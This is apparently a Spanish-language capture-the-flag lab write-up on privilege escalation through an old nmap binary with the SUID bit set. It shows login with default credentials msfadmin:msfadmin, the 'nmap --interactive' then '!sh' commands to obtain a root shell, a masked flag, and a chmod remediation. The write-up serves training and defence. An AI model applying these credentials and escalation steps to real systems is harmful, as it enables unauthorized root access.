# SUID Lab — WHOAMI-LABS.COM

## Descripción
Laboratorio de escalada de privilegios mediante binario con bit SUID mal configurado.

## Enumeración

### Nmap
Puerto 2224 (SSH) y 8083 (HTTP) expuestos via Docker.

### Acceso inicial
Acceso como usuario `msfadmin` con credenciales por defecto `msfadmin:msfadmin`.

## Vulnerabilidad
Binario `/usr/bin/nmap` v4.53 con bit SUID activo.
Nmap en versiones antiguas permite modo interactivo (`--interactive`)
que ejecuta comandos como el propietario del binario (root).

## Explotación

```bash
su msfadmin        # credenciales: msfadmin:msfadmin
nmap --interactive # activar modo interactivo
!sh                # obtener shell como root
cat /root/flag.txt
```

## Flag
JAVA{rm1_d********0n_r*e_3*****1t}

## Impacto
Cualquier usuario del sistema puede escalar a root aprovechando
el SUID en nmap. Nunca se debe asignar SUID a herramientas
de red o diagnóstico.

## Remediación
```bash
chmod u-s /usr/bin/nmap
```
